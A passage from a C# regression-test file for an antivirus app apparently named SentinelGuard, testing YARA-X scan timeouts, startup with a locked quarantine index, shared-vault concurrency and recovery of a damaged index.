        var removedHit = await yrOrch.ScanFileAsync(goneFile, precomputedYaraHits: yaraHit, skipIndividualYara: true);
        AssertCheck(lockedHit.RiskScore == 65 && lockedHit.ThreatLevel == ThreatLevel.High && lockedHit.ErrorMessage.Length > 0 &&
                    removedHit.RiskScore == 65 && removedHit.ThreatLevel == ThreatLevel.High && lockedPlain.ThreatLevelDisplay == "未掃描",
            "回歸 #34: 命中後檔案遭鎖定或移除，仍保留證據與風險分數",
            $"locked={lockedHit.RiskScore}/{lockedHit.ThreatLevelDisplay}, removed={removedHit.RiskScore}/{removedHit.ThreatLevelDisplay}, plain={lockedPlain.ThreatLevelDisplay}");
    }

    // 32f. A yr.exe that never exits is killed, together with its children
    var stuckExe = Path.Combine(tempRoot, "stuck_yr.cmd");
    File.WriteAllText(stuckExe, "@if not \"%1\"==\"scan\" exit /b 1\r\n@ping -n 90 127.0.0.1 >nul\r\n");
    var stuckYara = new YaraXEngine(Path.Combine(yrRules, "yara"), Path.Combine(tempRoot, "stuck_appdata"), stuckExe)
        { RunTimeout = TimeSpan.FromSeconds(1), KillGrace = TimeSpan.FromSeconds(1) };
    var stuckClock = System.Diagnostics.Stopwatch.StartNew();
    HashSet<string>? stuckFiles = null;
    using (var hangGuard = new CancellationTokenSource(TimeSpan.FromSeconds(20)))
    {
        try { (_, stuckFiles) = await stuckYara.ScanBatchWithStatusAsync([betaProbe, cacheProbe], lowCpuMode: false, hangGuard.Token); }
        catch (OperationCanceledException) { }
    }
    AssertCheck(stuckFiles?.Count == 2, "回歸 #32f: YARA-X 不結束時由程式強制終止並標示未完成",
        $"{(stuckFiles is null ? "HUNG" : $"incomplete={stuckFiles.Count}")}, {stuckClock.Elapsed.TotalSeconds:F1}s");

    // 35. A locked quarantine index at startup must not keep the real app from starting its monitors
    var uiBin = Path.GetFullPath(Path.Combine(AppContext.BaseDirectory, "..", "..", "..", "..", "SentinelGuard.UI", "bin", "Release"));
    var uiSource = Directory.Exists(uiBin) ? Directory.GetFiles(uiBin, "SentinelGuard.exe", SearchOption.AllDirectories).FirstOrDefault() : null;
    if (uiSource is null)
    {
        AssertCheck(false, "回歸 #35: 隔離索引被鎖定時仍啟動防護", "build SentinelGuard.sln -c Release first");
    }
    else
    {
        // A portable copy keeps its settings and logs inside the test folder
        var uiDir = Path.Combine(tempRoot, "ui");
        var uiSourceDir = Path.GetDirectoryName(uiSource)!;
        foreach (var f in Directory.GetFiles(uiSourceDir, "*", SearchOption.AllDirectories))
        {
            var copy = Path.Combine(uiDir, Path.GetRelativePath(uiSourceDir, f));
            Directory.CreateDirectory(Path.GetDirectoryName(copy)!);
            File.Copy(f, copy);
        }
        File.WriteAllText(Path.Combine(uiDir, "portable.flag"), "");
        var uiData = Path.Combine(uiDir, "data");
        var uiVault = Path.Combine(uiData, "Quarantine");
        var uiWatched = Path.Combine(tempRoot, "ui_watched");
        Directory.CreateDirectory(uiVault);
        Directory.CreateDirectory(uiWatched);
        File.WriteAllText(Path.Combine(uiData, "settings.json"), JsonSerializer.Serialize(new AppSettings
        {
            MonitoredFolders = [uiWatched], AutoQuarantineEnabled = true, AutoQuarantineThreshold = 55,
            AutoCheckAppUpdatesOnStartup = false, SilentAutoUpdateApp = false, AutoUpdateClamDbEnabled = false, EnableClamAv = false
        }));
        var uiIndex = Path.Combine(uiVault, "vault_index.json");
        File.WriteAllText(uiIndex, "[]");
        System.Diagnostics.Process ui;
        using (new FileStream(uiIndex, FileMode.Open, FileAccess.ReadWrite, FileShare.None))
        {
            ui = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(Path.Combine(uiDir, "SentinelGuard.exe")) { UseShellExecute = false })!;
            for (int i = 0; i < 60 && !ui.HasExited && ui.MainWindowHandle == 0; i++) { await Task.Delay(500); ui.Refresh(); }
            await Task.Delay(3000);
        }
        // The index is readable again: a running file monitor now quarantines the self-test sample
        var uiSample = EicarTestHelper.CreateBenignHeuristicTestScript(uiWatched);
        for (int i = 0; i < 20 && File.Exists(uiSample); i++)
        {
            await Task.Delay(1000);
        }
        bool uiProtects = !File.Exists(uiSample) && Directory.GetFiles(uiVault, "*.sgq").Length == 1;
        bool uiLogged = File.Exists(Path.Combine(uiData, "error.log"));
        bool uiAlive = !ui.HasExited;
        if (uiAlive) ui.Kill(entireProcessTree: true);
        ui.WaitForExit(5000);
        ui.Dispose();
        AssertCheck(uiAlive && uiProtects && uiLogged, "回歸 #35: 隔離索引被鎖定時仍啟動防護",
            $"alive={uiAlive}, monitorRunning={uiProtects}, logged={uiLogged}");
    }

    // 36. Two processes sharing one vault. File locks work the same between two instances in one process.
    var sharedData = Path.Combine(tempRoot, "shared_vault");
    var sharedFiles = Path.Combine(tempRoot, "shared_files");
    Directory.CreateDirectory(sharedFiles);
    var vaults = new[] { new QuarantineService(sharedData), new QuarantineService(sharedData) };
    var sharedResults = await Task.WhenAll(vaults.Select((vault, v) => Task.Run(() =>
        Enumerable.Range(0, 12).Select(i =>
        {
            var file = Path.Combine(sharedFiles, $"v{v}_{i}.txt");
            File.WriteAllText(file, $"content {v} {i}");
            return vault.QuarantineFile(new FileScanReport { FilePath = file });
        }).ToList())));
    var sharedOk = sharedResults.SelectMany(r => r).ToList();
    var sharedIds = vaults[0].GetAllRecords().Select(r => r.Id).ToHashSet();
    int lostRecords = sharedOk.Count(r => r.Success && !sharedIds.Contains(r.Record!.Id));
    AssertCheck(sharedOk.All(r => r.Success) && lostRecords == 0 && sharedIds.Count == 24,
        "回歸 #36a: 兩個執行個體同時隔離時不遺失任何紀錄",
        $"ok={sharedOk.Count(r => r.Success)}/24, records={sharedIds.Count}, lost={lostRecords}");

    // 36b. The vault stays locked by someone else -> a clear failure, and the original survives
    var busyFile = Path.Combine(sharedFiles, "busy.txt");
    File.WriteAllText(busyFile, "busy");
    using (new FileStream(Path.Combine(vaults[0].VaultDirectory, "vault.lock"), FileMode.OpenOrCreate, FileAccess.ReadWrite, FileShare.None))
    {
        var busy = vaults[0].QuarantineFile(new FileScanReport { FilePath = busyFile });
        var busyRestore = vaults[0].RestoreFile(sharedOk[0].Record?.Id ?? "");
        AssertCheck(!busy.Success && !busyRestore.Success && File.Exists(busyFile) && vaults[0].GetAllRecords().Count == sharedIds.Count,
            "回歸 #36b: 保險庫被佔用時回報失敗並保留原始檔案", busy.Message);
    }

    // 36c. A locked index is an error, never an empty vault
    var sharedIndex = Path.Combine(vaults[0].VaultDirectory, "vault_index.json");
    using (new FileStream(sharedIndex, FileMode.Open, FileAccess.Read, FileShare.None))
    {
        var lockedIndex = vaults[0].QuarantineFile(new FileScanReport { FilePath = busyFile });
        AssertCheck(!lockedIndex.Success && File.Exists(busyFile), "回歸 #36c: 隔離索引無法讀取時不當成空白索引", lockedIndex.Message);
    }

    // 37. A damaged index is recovered once, not copied again on every read
    File.WriteAllText(sharedIndex, "{ truncated");
    int recovered = 0;
    for (int i = 0; i < 3; i++)
    {
        recovered = vaults[0].GetAllRecords().Count;
        await Task.Delay(1100); // the copies are named by second
    }
    int corruptCopies = Directory.GetFiles(vaults[0].VaultDirectory, "*.corrupt-*").Length;
    AssertCheck(recovered == sharedIds.Count && corruptCopies == 1 && File.ReadAllText(sharedIndex).StartsWith('['),
        "回歸 #37: 損毀的隔離索引只復原一次", $"records={recovered}, copies={corruptCopies}");
}
finally
{
    try { Directory.Delete(tempRoot, recursive: true); } catch { }
}

Console.WriteLine();
Console.WriteLine(failures == 0
    ? $"=== ALL CHECKS PASSED ({passed} passed, 0 failures) ==="
    : $"=== VERIFICATION FAILED ({passed} passed, {failures} failures) ===");
Environment.Exit(failures == 0 ? 0 : 1);
